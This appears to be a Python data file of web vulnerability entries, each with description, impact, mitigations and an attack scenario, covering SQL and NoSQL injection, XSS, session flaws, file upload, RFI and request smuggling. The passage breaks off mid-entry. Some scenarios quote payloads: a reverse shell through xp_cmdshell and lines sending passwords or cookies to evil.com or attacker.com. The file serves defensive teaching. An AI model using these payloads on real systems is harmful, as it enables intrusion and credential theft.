WEB_EXTENDED3_VULNS = [

    # ── SQL Injection variants ────────────────────────────────────────────────
    {
        "slug": "sqli-stacked-queries",
        "title": "SQL Injection — Stacked Queries",
        "category_slug": "web",
        "parent_slug": "sqli",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "Stacked queries SQL injection (also called batched queries) allows the attacker to terminate "
            "the original SQL statement with a semicolon and append additional, completely independent "
            "SQL statements. Unlike UNION-based injection which is constrained to SELECT, stacked queries "
            "permit arbitrary INSERT, UPDATE, DELETE, DROP, and stored procedure calls. Support depends "
            "on the database driver and language: MS SQL Server and PostgreSQL natively allow stacked "
            "queries; MySQL via mysqli_multi_query in PHP; Oracle generally does not allow stacking."
        ),
        "impact": (
            "Stacked queries enable an attacker to perform arbitrary database modifications: creating "
            "administrative users, dropping tables, executing system stored procedures (xp_cmdshell on "
            "MSSQL, COPY ... FROM PROGRAM on PostgreSQL) for OS command execution, and writing webshells "
            "via INTO OUTFILE. The attack surface expands from data extraction to full database and "
            "potentially host compromise."
        ),
        "mitigations": [
            "Use parameterised queries / prepared statements for all database access",
            "Use database driver APIs that disable multi-statement execution by default",
            "Apply principle of least privilege to database accounts — restrict DDL and stored procedure execution",
            "Disable dangerous functions like xp_cmdshell, sp_OACreate, COPY ... FROM PROGRAM",
            "Implement WAF rules to detect semicolon-separated SQL payloads outside of expected positions",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A search endpoint /search?q=foo passes user input into an MSSQL query. An attacker submits "
            "?q=foo'; EXEC xp_cmdshell 'powershell -enc <base64-rev-shell>'-- causing the server to "
            "execute a reverse shell command after the legitimate SELECT, returning a SYSTEM-level "
            "shell to the attacker."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/SQL_Injection",
        ],
        "tags": ["sqli", "stacked-queries", "rce", "xp_cmdshell", "web"],
    },
    {
        "slug": "sqli-out-of-band",
        "title": "SQL Injection — Out-of-Band (OAST)",
        "category_slug": "web",
        "parent_slug": "sqli",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Out-of-Band SQL injection extracts data through a side-channel by causing the database "
            "to make an outbound network connection (DNS, HTTP, SMB) with the exfiltrated data embedded "
            "in the request. This is invaluable when blind SQL injection is too slow and stacked or "
            "UNION-based injection is not viable. Common techniques include MSSQL xp_dirtree to a "
            "controlled UNC path, Oracle UTL_HTTP and UTL_INADDR.GET_HOST_ADDRESS, MySQL LOAD_FILE on "
            "a UNC share, and PostgreSQL COPY TO PROGRAM with curl."
        ),
        "impact": (
            "OAST SQLi allows fast, reliable data exfiltration from blind injection points — particularly "
            "valuable when the application returns no output or error variation. It also confirms vulnerabilities "
            "that would otherwise be undetectable. Burp Collaborator and interactsh are commonly used "
            "for OAST data collection."
        ),
        "mitigations": [
            "Use parameterised queries to prevent injection at the source",
            "Restrict database server outbound network access via firewall rules",
            "Disable dangerous functions: xp_dirtree, UTL_HTTP, COPY TO PROGRAM, LOAD_FILE",
            "Run database servers in network segments without DNS resolution to public domains",
            "Monitor DNS query logs from the database server for unexpected hostname patterns",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A blind SQLi exists on /api/search but inference via timing is too slow. The attacker uses "
            "Oracle: ' || UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE id=1)||'.attacker.com')-- "
            "causing a DNS lookup containing the password to the attacker's controlled DNS server, "
            "exfiltrating the credential in a single request."
        ),
        "references": [
            "https://portswigger.net/web-security/sql-injection/blind#out-of-band-oast-techniques",
        ],
        "tags": ["sqli", "oast", "blind", "dns-exfiltration", "web"],
    },
    {
        "slug": "nosql-injection",
        "title": "NoSQL Injection (MongoDB / CouchDB / Redis)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "NoSQL databases (MongoDB, CouchDB, DynamoDB, Redis) use query languages that are not SQL "
            "but are still vulnerable to injection when user input is concatenated into queries. MongoDB "
            "queries accept JavaScript objects and operators; passing a JSON object instead of a string "
            "for a parameter can use operators like $ne, $gt, or $where to bypass authentication. "
            "Server-side JavaScript evaluation in MongoDB ($where) can lead to JavaScript injection. "
            "Redis CONFIG SET commands can write webshells if exposed via injection."
        ),
        "impact": (
            "NoSQL injection enables authentication bypass (login with {username:'admin', password:{$ne:''}}), "
            "data extraction via boolean inference, server-side JavaScript execution in MongoDB, and in "
            "Redis-based deployments, arbitrary file write leading to RCE. The injection patterns are "
            "less commonly understood than SQL injection, leading to incomplete defensive coverage."
        ),
        "mitigations": [
            "Always cast user input to expected primitive types (string, number) before query construction",
            "Use parameterised query APIs provided by the database driver (e.g., pymongo with explicit dict)",
            "Reject request bodies that contain MongoDB operator characters ($, .) where they are not expected",
            "Disable server-side JavaScript execution in MongoDB (--noscripting flag)",
            "Validate that JSON input fields conform to expected schema (string vs. object)",
        ],
        "cwe_ids": ["CWE-943", "CWE-89"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A login endpoint POST /login takes JSON: {username:'...', password:'...'}. An attacker "
            "submits {username:'admin', password:{$ne:'foo'}}. The MongoDB query "
            "db.users.findOne({username:'admin', password:{$ne:'foo'}}) returns the admin user since "
            "any password not equal to 'foo' matches, granting login bypass."
        ),
        "references": [
            "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection",
        ],
        "tags": ["nosql", "mongodb", "injection", "auth-bypass", "web"],
    },
    {
        "slug": "sqli-second-order-stored",
        "title": "SQL Injection — Second-Order Stored",
        "category_slug": "web",
        "parent_slug": "sqli",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Second-order SQL injection occurs when malicious input is safely stored (e.g., during "
            "registration with proper escaping) but later retrieved and used in a different SQL query "
            "without re-sanitisation. The classic pattern: a username containing a single quote is "
            "stored correctly, but later a profile-update query concatenates the stored username into "
            "a new SQL statement, triggering injection. This bypasses tools that test only the immediate "
            "input/output relationship of each endpoint."
        ),
        "impact": (
            "Second-order injection is hard to detect with automated scanners because the injection "
            "point and the trigger point are different requests. Impact is the same as first-order "
            "SQLi — full database compromise — but the storage component creates a delayed, persistent "
            "attack that can be triggered by administrative actions, scheduled jobs, or other users' activity."
        ),
        "mitigations": [
            "Use parameterised queries everywhere, including for data read from the database",
            "Treat all data from the database as untrusted in terms of SQL syntax — always parameterise",
            "Avoid concatenating any value (even those previously stored) into SQL strings",
            "Include second-order test patterns in security testing using tools like sqlmap with --second-url",
            "Code review for any SQL query construction that includes data not originating from the current request",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A user registers with username `admin'--`. The registration endpoint uses parameterised "
            "INSERT (safe). Later, an admin tools page runs `SELECT * FROM logs WHERE username='` + username + `'` "
            "with the stored value, triggering injection that returns all log rows including those for "
            "other users."
        ),
        "references": [
            "https://portswigger.net/web-security/sql-injection",
        ],
        "tags": ["sqli", "second-order", "stored", "web"],
    },

    # ── XSS variants ──────────────────────────────────────────────────────────
    {
        "slug": "xss-self-xss",
        "title": "XSS — Self-XSS (Social Engineering Vector)",
        "category_slug": "web",
        "parent_slug": "xss",
        "severity": "Low",
        "platform_tags": ["web"],
        "description": (
            "Self-XSS is a vulnerability where a user can only execute script in their own browser session "
            "(e.g., by pasting it into the DevTools console or a search box that only their own browser sees). "
            "While not directly exploitable against other users, self-XSS becomes dangerous when paired with "
            "social engineering: attackers convince victims to paste malicious code into their own browser "
            "console with promises like 'unlock hidden features' or 'enable dark mode for Facebook'. "
            "The Facebook console warning was specifically introduced as a result of self-XSS social "
            "engineering campaigns."
        ),
        "impact": (
            "Successful self-XSS social engineering allows full account compromise, session hijacking, "
            "and posting/messaging on behalf of the victim. Browser warnings (like Facebook's red "
            "console message) reduce but do not eliminate the threat. Self-XSS can also be chained "
            "with CSRF to escalate to a more impactful attack pattern."
        ),
        "mitigations": [
            "Display a console warning message to deter social-engineered self-XSS pastes",
            "Use HttpOnly cookies so console-pasted scripts cannot access session cookies directly",
            "Implement strict CSP to limit what pasted scripts can do",
            "User education about not pasting unknown code into the browser console",
            "Consider self-XSS issues as triggers for CSRF or clickjacking review",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker posts on a forum: 'Want to see who viewed your profile? Press F12, paste this "
            "in the Console, and hit Enter.' The pasted code uses fetch() with the user's session "
            "cookie to exfiltrate their profile data and send messages to their contacts."
        ),
        "references": [
            "https://www.facebook.com/help/168134929914064",
        ],
        "tags": ["xss", "self-xss", "social-engineering", "web"],
    },
    {
        "slug": "xss-postmessage",
        "title": "XSS via postMessage Sink",
        "category_slug": "web",
        "parent_slug": "xss",
        "severity": "High",
        "platform_tags": ["web", "browser"],
        "description": (
            "DOM-based XSS via postMessage occurs when a window's message event listener takes the "
            "event.data value and passes it to a dangerous sink (innerHTML, eval, document.write, "
            "Function constructor) without origin validation or sanitisation. An attacker who can "
            "embed the target page in an iframe (or open it as a window) can call postMessage with "
            "arbitrary script content, achieving DOM XSS without needing a stored or reflected vector."
        ),
        "impact": (
            "postMessage XSS bypasses many traditional XSS defences (no URL parameter required, no "
            "server-side reflection). It enables cookie theft, account takeover, and defacement in "
            "any application that listens to message events with insecure handlers. Many widely-used "
            "embeddable widgets, OAuth callback frames, and SSO popups have historically been vulnerable."
        ),
        "mitigations": [
            "Validate event.origin against an allowlist before processing message data",
            "Never pass message data to innerHTML, document.write, eval, or Function — use textContent and safe DOM methods",
            "Use a CSP with frame-ancestors to restrict who can embed the page",
            "Sanitise message content with DOMPurify if it must be rendered as HTML",
            "Document the expected message protocol for each listener and reject malformed messages",
        ],
        "cwe_ids": ["CWE-79", "CWE-346"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A chat widget on a site has window.addEventListener('message', e => { chatBox.innerHTML = e.data }) "
            "with no origin check. An attacker creates a page that opens the chat widget in an iframe and "
            "posts: `<img src=x onerror='fetch(\"//evil.com?c=\"+document.cookie)'>` — exfiltrating "
            "any visitor's cookies on the parent site."
        ),
        "references": [
            "https://portswigger.net/web-security/dom-based/controlling-the-web-message-source",
        ],
        "tags": ["xss", "postmessage", "dom", "browser", "web"],
    },
    {
        "slug": "xss-via-svg",
        "title": "XSS via SVG File Upload",
        "category_slug": "web",
        "parent_slug": "xss",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "SVG (Scalable Vector Graphics) files are XML-based and can contain embedded JavaScript "
            "via <script> tags or event handlers (onload, onclick). When applications accept SVG "
            "uploads — for avatars, document attachments, or icons — and serve them with a non-image "
            "Content-Type or in a context where the browser parses them as HTML/SVG, the embedded "
            "JavaScript executes in the application's origin. This affects file upload flows in image "
            "hosts, chat applications, document editors, and ticketing systems."
        ),
        "impact": (
            "An attacker can upload an SVG containing JavaScript that executes when other users view "
            "the file. Since SVGs are often served from the same origin as the application, the "
            "JavaScript has access to the victim's session cookies, can make authenticated API calls, "
            "and can perform full account compromise. SVG XSS is a stored XSS that affects every viewer "
            "of the malicious file."
        ),
        "mitigations": [
            "Sanitise uploaded SVGs server-side using DOMPurify or svg-sanitizer to strip scripts and event handlers",
            "Serve user-uploaded files from a separate sandbox domain (e.g., usercontent.example.com)",
            "Set Content-Disposition: attachment to force download instead of inline rendering",
            "Reject SVG uploads entirely if vector graphics are not required",
            "Convert uploaded SVGs to raster images (PNG/JPEG) server-side before serving",
        ],
        "cwe_ids": ["CWE-79", "CWE-434"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A profile avatar upload accepts SVG files. An attacker uploads an SVG with: "
            "`<svg xmlns=\"http://www.w3.org/2000/svg\"><script>fetch('//evil.com?c='+document.cookie)</script></svg>`. "
            "When other users view the attacker's profile, the SVG renders inline with the embedded "
            "script executing and stealing each viewer's session cookie."
        ),
        "references": [
            "https://research.securitum.com/the-curious-case-of-copy-paste/",
        ],
        "tags": ["xss", "svg", "file-upload", "stored", "web"],
    },

    # ── Authentication / Session ──────────────────────────────────────────────
    {
        "slug": "session-fixation-detail",
        "title": "Session Fixation",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Session fixation is an attack where the attacker sets a known session ID for the victim "
            "before authentication, then waits for the victim to authenticate using that session ID. "
            "After login, the attacker uses the same session ID to access the victim's authenticated "
            "session. Vulnerable applications fail to rotate session IDs upon successful authentication, "
            "allowing pre-set session identifiers (delivered via URL parameter, cookie injection via XSS, "
            "or subdomain overlap) to remain valid post-login."
        ),
        "impact": (
            "Session fixation enables full account takeover by allowing the attacker to authenticate "
            "as the victim using a known session ID. Unlike credential theft, the attacker doesn't "
            "need the password — they leverage the victim's own login action against a controlled "
            "session. Banks, e-commerce, and SaaS applications without session rotation are commonly affected."
        ),
        "mitigations": [
            "Always regenerate the session ID after successful authentication and privilege changes",
            "Reject session IDs supplied via URL parameters; only accept them from cookies",
            "Set the Secure and HttpOnly flags on session cookies",
            "Set SameSite=Strict on session cookies to prevent cross-site session injection",
            "Bind sessions to client characteristics (User-Agent, IP fingerprint) and invalidate on mismatch",
        ],
        "cwe_ids": ["CWE-384"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker sends a phishing link: https://victim-bank.com/login?JSESSIONID=ATTACKER_KNOWN_ID. "
            "The victim clicks, the application accepts the URL-supplied session ID, the victim logs in, "
            "and the application reuses the same ID for the authenticated session. The attacker uses "
            "the same ID to access the victim's account."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Session_fixation",
        ],
        "tags": ["session-fixation", "authentication", "session-management", "web"],
    },
    {
        "slug": "session-not-invalidated-on-logout",
        "title": "Session Not Invalidated on Logout",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "description": (
            "Many applications implement logout solely on the client side — clearing the session cookie "
            "or local storage — without server-side session invalidation. The session token remains "
            "valid on the server until expiry. An attacker who captured the session token (via XSS, "
            "MITM, malware, or shared device access) can continue to use it after the user has "
            "explicitly logged out. JWT-based systems are particularly susceptible because tokens are "
            "stateless and natively long-lived; revocation requires explicit token denylist or short TTLs."
        ),
        "impact": (
            "Tokens that remain valid after logout enable persistent unauthorized access. Shared computer "
            "scenarios (libraries, kiosks, hot-desks) become higher risk: the next user may not see "
            "obvious logged-in state, but the token captured from memory or an open tab can still be used. "
            "JWT-based APIs without revocation can leave compromised tokens usable for hours or days."
        ),
        "mitigations": [
            "Invalidate session records server-side on logout, password change, and privilege escalation",
            "For JWT: maintain a short TTL (15 minutes) plus a refresh token with revocation support",
            "Maintain a token denylist (Redis with TTL matching token expiry) for explicit revocation",
            "Bind sessions to a per-user version counter that can be incremented on logout",
            "Provide a 'logout from all devices' feature that increments the session version",
        ],
        "cwe_ids": ["CWE-613"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A user logs out of a SaaS app from a shared library computer. The JWT in localStorage "
            "is cleared, but the JWT was captured by malware before logout. The attacker uses the "
            "captured JWT for the next 24 hours (its TTL) — the application has no way to reject it "
            "as there is no server-side session record or token denylist."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html",
        ],
        "tags": ["session", "logout", "jwt", "revocation", "web"],
    },
    {
        "slug": "remember-me-token-weakness",
        "title": "Insecure 'Remember Me' Token",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "'Remember Me' functionality stores a long-lived authentication token on the user's "
            "device, allowing automatic re-authentication. Insecure implementations include: predictable "
            "tokens (sequential, MD5 of username, base64-encoded credentials), tokens stored without "
            "Secure/HttpOnly flags, tokens not bound to device characteristics, and tokens that grant "
            "the same privileges as a fresh login (allowing password change without re-authentication). "
            "Some applications even store the actual password in a 'remember me' cookie."
        ),
        "impact": (
            "Compromised remember-me tokens grant persistent account access without requiring the "
            "password. Users typically don't realize the token has been compromised since their "
            "password is unchanged. Tokens stored in plaintext on disk can be stolen by malware, "
            "shared computer access, or device theft. Predictable tokens enable mass account takeover."
        ),
        "mitigations": [
            "Generate cryptographically random remember-me tokens (≥128 bits of entropy)",
            "Store tokens server-side with hashing (treat them like passwords) and short revocation windows",
            "Require fresh password authentication for sensitive actions (password change, account deletion)",
            "Bind remember-me tokens to specific devices using device fingerprints",
            "Provide users a list of active remember-me devices and the ability to revoke them individually",
        ],
        "cwe_ids": ["CWE-330", "CWE-613"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A web application stores a remember-me cookie as base64(username:password). An attacker "
            "with brief access to the user's laptop opens DevTools, copies the cookie, and base64-decodes "
            "it to reveal the user's actual password — gaining permanent account access plus "
            "credentials for password reuse attacks on other sites."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html",
        ],
        "tags": ["remember-me", "authentication", "session", "web"],
    },
    {
        "slug": "credential-stuffing",
        "title": "Credential Stuffing",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "Credential stuffing is a high-volume automated attack using lists of leaked username/password "
            "pairs from third-party data breaches. Because users frequently reuse passwords across services, "
            "even a single small percentage of successful logins from millions of attempts yields many "
            "valid accounts. The attack does not require any vulnerability in the target application beyond "
            "lack of rate limiting, captcha, anomaly detection, and breach-credential checks. Tools like "
            "Sentry MBA and Open Bullet make credential stuffing accessible to low-skill attackers."
        ),
        "impact": (
            "Credential stuffing leads to mass account takeover, fraudulent transactions, account "
            "lockouts (DoS), customer support cost spikes, and reputational damage. Even read-only "
            "account access enables PII harvesting that can be sold or used for further targeted attacks. "
            "Streaming services, e-commerce, and financial platforms are common targets."
        ),
        "mitigations": [
            "Implement rate limiting per IP, per username, and per account globally",
            "Use CAPTCHA after a threshold of failed attempts; consider invisible reCAPTCHA",
            "Check submitted passwords against the HaveIBeenPwned API to detect breached credentials",
            "Require multi-factor authentication, especially for high-value accounts",
            "Deploy bot detection (PerimeterX, Akamai Bot Manager, Cloudflare Bot Fight) at the edge",
        ],
        "cwe_ids": ["CWE-307", "CWE-521"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker downloads a 50-million credential dump from the dark web and runs Sentry MBA "
            "against an e-commerce login API. With 0.5% match rate (typical for credential reuse), "
            "they obtain 250,000 valid accounts in 12 hours. They then place fraudulent orders worth "
            "over $2M before fraud monitoring triggers."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Credential_stuffing",
        ],
        "tags": ["credential-stuffing", "brute-force", "automation", "authentication", "web"],
    },

    # ── File / Path / Upload ──────────────────────────────────────────────────
    {
        "slug": "unrestricted-file-upload",
        "title": "Unrestricted File Upload",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "Unrestricted file upload vulnerabilities occur when applications accept and store user-supplied "
            "files without validating their type, content, name, or size. Common failures include: relying "
            "only on client-side validation, checking only the file extension or Content-Type header (both "
            "client-controlled), failing to rename uploaded files, storing files in web-accessible directories, "
            "and not scanning uploaded content. An attacker can upload server-side scripts (PHP, JSP, ASPX) "
            "or files with double extensions (shell.php.jpg) to achieve direct code execution."
        ),
        "impact": (
            "The most severe outcome is remote code execution via uploaded webshells, granting the attacker "
            "the full privileges of the web server process. Lesser impacts include malware distribution from "
            "the trusted domain, defacement, storage exhaustion DoS, XSS via uploaded HTML, and SSRF or RCE "
            "via crafted file formats (malicious PDF, Office, or image files exploiting parser vulnerabilities)."
        ),
        "mitigations": [
            "Validate file content via magic-byte inspection, not extension or Content-Type",
            "Rename uploaded files to random IDs and never trust user-supplied filenames",
            "Store uploaded files outside the web root or in object storage with no execution permissions",
            "Use a separate sandbox domain for serving user uploads (e.g., usercontent.example.com)",
            "Scan uploads with antivirus/EDR and limit file size, MIME types, and rate per user",
        ],
        "cwe_ids": ["CWE-434"],
        "owasp_refs": ["A04:2021", "A05:2021"],
        "cve_ids": [],
        "scenario": (
            "An online forum allows avatar uploads, accepting any file with image/* Content-Type. "
            "An attacker uploads a file named avatar.php with Content-Type: image/jpeg containing "
            "PHP webshell code. The server stores it as /uploads/avatar.php; accessing the URL "
            "executes the PHP code, giving the attacker arbitrary command execution."
        ),
        "references": [
            "https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload",
        ],
        "tags": ["file-upload", "webshell", "rce", "web"],
    },
    {
        "slug": "directory-traversal-windows",
        "title": "Directory Traversal — Windows-Specific Patterns",
        "category_slug": "web",
        "parent_slug": "path-traversal",
        "severity": "High",
        "platform_tags": ["web", "windows"],
        "description": (
            "On Windows web servers, directory traversal payloads can use backslash separators (..\\), "
            "mixed slash variants (..\\..\\..\\..\\), 8.3 short filename equivalents (PROGRA~1), UNC paths "
            "(\\\\evil\\share), alternate data streams (file.txt::$DATA), and Unicode normalization "
            "to bypass naive path filters. Windows is also case-insensitive and forgives trailing dots and "
            "spaces in filenames, expanding the attack surface beyond what a Unix-trained developer might "
            "anticipate."
        ),
        "impact": (
            "Windows path traversal can read sensitive system files (C:\\Windows\\win.ini, C:\\inetpub\\wwwroot\\web.config), "
            "extract IIS application credentials from web.config, retrieve SAM files from system32\\config "
            "(if accessible), or write to startup folders for persistence. UNC path traversal can trigger "
            "outbound SMB authentication for NTLM hash capture and relay attacks."
        ),
        "mitigations": [
            "Canonicalise file paths and validate they remain within the intended directory",
            "Reject any user input containing backslash, forward slash, colon, or path separators",
            "Run web server processes with minimum filesystem permissions",
            "Block outbound SMB from web servers to prevent UNC-based attacks",
            "Test path filters with both Unix and Windows traversal patterns including encoded variants",
        ],
        "cwe_ids": ["CWE-22"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An IIS application reads files via /view?file=report.pdf. An attacker submits "
            "/view?file=..\\..\\..\\..\\inetpub\\wwwroot\\web.config and retrieves the IIS configuration "
            "containing database connection strings with plaintext credentials."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Path_Traversal",
        ],
        "tags": ["path-traversal", "windows", "iis", "web"],
    },
    {
        "slug": "file-inclusion-rfi",
        "title": "Remote File Inclusion (RFI)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["web", "php"],
        "description": (
            "Remote File Inclusion (RFI) is a vulnerability where an application includes (executes) a "
            "remote file specified by user input. PHP applications using include(), require(), include_once(), "
            "or require_once() with user-controllable URLs are most commonly affected, especially when "
            "allow_url_include is enabled in php.ini. The attacker hosts a malicious script on their server "
            "and supplies its URL as the include parameter. Java applications can be affected through "
            "Spring/JSP includes or template engines that fetch remote templates."
        ),
        "impact": (
            "RFI provides immediate remote code execution under the web server's identity. The attacker "
            "controls the entire content of the included file, allowing webshell deployment, reverse "
            "shell creation, source code exfiltration, and lateral movement. Unlike LFI, RFI does not "
            "require any pre-existing file on the target — the attacker hosts the payload externally."
        ),
        "mitigations": [
            "Disable allow_url_fopen and allow_url_include in php.ini",
            "Never pass user input to include/require functions; use a static allowlist of file paths",
            "Apply egress firewall rules to prevent web servers from making outbound HTTP requests",
            "Use modern frameworks that load templates from compiled paths, not arbitrary URLs",
            "Code review for any include/require statement using request data",
        ],
        "cwe_ids": ["CWE-98"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A legacy PHP CMS includes templates via include($_GET['template'].'.php'). An attacker "
            "submits ?template=http://evil.com/shell — the server fetches and executes evil.com/shell.php "
            "as if it were local PHP code, dropping a webshell that grants persistent OS access."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Remote_File_Inclusion",
        ],
        "tags": ["rfi", "file-inclusion", "rce", "php", "web"],
    },

    # ── HTTP Smuggling Variants ───────────────────────────────────────────────
    {
        "slug": "http-smuggling-cl-te",
        "title": "HTTP Request Smuggling — CL.TE",
        "category_slug": "web",
        "parent_slug": "http-request-smuggling",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "CL.TE request smuggling occurs when a front-end proxy uses the Content-Length header to "
            "determine request boundaries but the back-end uses the Transfer-Encoding: chunked header. "
            "An attacker crafts a request with both headers: the front-end forwards the entire body as a "
            "single request, but the back-end terminates the request at the first 0\\r\\n\\r\\n chunk delimiter, "
            "leaving the remaining bytes interpreted as the start of the next request — which can be "
            "smuggled to bypass front-end controls."
        ),
        "impact": (
            "CL.TE smuggling allows bypassing WAFs and access controls enforced at the front-end, "
            "capturing other users' requests via response queue poisoning, performing cache poisoning, "
            "and stealing credentials sent in subsequent requests on the same back-end connection. "
            "The attack persists across multiple connections and can affect every user of the application."
        ),
        "mitigations": [
            "Use HTTP/2 end-to-end between front-end and back-end to eliminate header ambiguity",
            "Configure the front-end to reject requests containing both Content-Length and Transfer-Encoding",
            "Disable connection reuse to back-end servers when CL/TE handling cannot be normalized",
            "Use a WAF that detects and blocks HTTP smuggling attack patterns",
            "Test with PortSwigger's HTTP Request Smuggler Burp extension regularly",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "Behind a CDN (using CL) is an application server (using TE). An attacker sends a POST "
            "with both headers and a body containing a smuggled GET /admin request. The CDN passes "
            "the full body. The back-end processes the smuggled GET as a separate request — bypassing "
            "the CDN's authentication enforcement on /admin."
        ),
        "references": [
            "https://portswigger.net/web-security/request-smuggling",
        ],
        "tags": ["http-smuggling", "cl.te", "desync", "proxy", "web"],
    },
    {
        "slug": "http-smuggling-te-cl",
        "title": "HTTP Request Smuggling — TE.CL",
        "category_slug": "web",
        "parent_slug": "http-request-smuggling",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "TE.CL smuggling is the reverse of CL.TE: the front-end uses Transfer-Encoding while the "
            "back-end uses Content-Length. By crafting a chunked body where the chunk boundaries differ "
            "from the CL value, the attacker causes the back-end to consume only part of the body, leaving "
            "the rest interpreted as a new request. This variant frequently affects deployments where "
            "the front-end is a modern proxy (Nginx, Cloudflare) and the back-end is older or non-compliant."
        ),
        "impact": (
            "Identical to CL.TE — front-end control bypass, request hijacking, cache poisoning, and "
            "credential theft. TE.CL is often more complex to exploit than CL.TE because the smuggled "
            "request must be encoded to fit within a chunked body, but the impact when successful is "
            "the same."
        ),
        "mitigations": [
            "Same controls as CL.TE: HTTP/2 end-to-end, header normalization, connection reuse limits",
            "Update back-end servers to RFC-compliant HTTP/1.1 implementations that prefer Transfer-Encoding when both are present",
            "Use a WAF capable of detecting smuggling regardless of variant",
            "Strip Transfer-Encoding from requests that should not contain it at the edge",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker crafts a chunked POST with Content-Length: 4 and a body containing a chunked "
            "encoding plus a smuggled GET /admin/delete-user request. The front-end follows TE; the "
            "back-end follows CL and reads only 4 bytes — leaving the smuggled admin request processed "
            "as the next user's traffic."
        ),
        "references": [
            "https://portswigger.net/web-security/request-smuggling",
        ],
        "tags": ["http-smuggling", "te.cl", "desync", "proxy", "web"],
    },

    # ── Misc classics ─────────────────────────────────────────────────────────
    {
        "slug": "verbose-error-messages",
        "title": "Verbose Error Messages and Stack Traces",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Low",
        "platform_tags": ["web"],
        "description": (
            "Web applications that display detailed error messages, stack traces, or framework-default "
            "error pages to end users leak valuable reconnaissance data. Stack traces reveal the framework "
            "and version (Django 4.2, Spring Boot 2.7), file paths, database schema, internal IPs, and "
            "occasionally credentials in connection strings or environment variables. Error pages from "
            "frameworks like Django's DEBUG mode, Symfony's profiler, or Tomcat default pages are "
            "particularly information-rich."
        ),
        "impact": (
            "Leaked error data accelerates targeted exploitation. Knowing the exact framework and version "
            "lets an attacker pick known CVEs. File paths and internal hostnames assist with LFI and SSRF "
            "exploitation. Database schema names from SQL errors guide UNION-based extraction queries. "
            "Stack traces have been known to leak API keys, database passwords, and JWT secrets in scenarios "
            "where they appear in request data."
        ),
        "mitigations": [
            "Disable DEBUG mode and detailed error reporting in production environments",
            "Implement custom generic error pages for all HTTP error codes",
            "Log full error details server-side; show only generic 'something went wrong' messages to users",
            "Configure framework error handlers to never include request data in error responses",
            "Test for verbose errors by sending invalid input, malformed payloads, and authentication errors",
        ],
        "cwe_ids": ["CWE-209", "CWE-200"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A Django app deployed with DEBUG=True crashes when given a malformed query parameter, "
            "displaying a full Django debug page including: Django version 3.2.4, all installed apps, "
            "the database settings (PostgreSQL connection string with password), and the SECRET_KEY — "
            "everything an attacker needs for full compromise."
        ),
        "references": [
            "https://owasp.org/www-community/Improper_Error_Handling",
        ],
        "tags": ["error-handling", "information-disclosure", "stack-trace", "web"],
    },
    {
        "slug": "weak-password-policy",
        "title": "Weak Password Policy",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "description": (
            "Weak password policies allow users to set passwords that are easily guessed via brute force "
            "or dictionary attacks. Common weaknesses include: minimum length under 8 characters, no "
            "complexity requirements (allowing 'password', '12345678'), no breach-list checking, allowing "
            "the username as the password, and no maximum length (which can break password storage). "
            "Modern guidance (NIST SP 800-63B) emphasises length over complexity and discourages forced "
            "rotation, but does mandate breach-list rejection."
        ),
        "impact": (
            "Weak passwords directly enable credential stuffing, password spraying, and brute-force "
            "attacks. Even with rate limiting, common passwords like 'Password1' will be tried first "
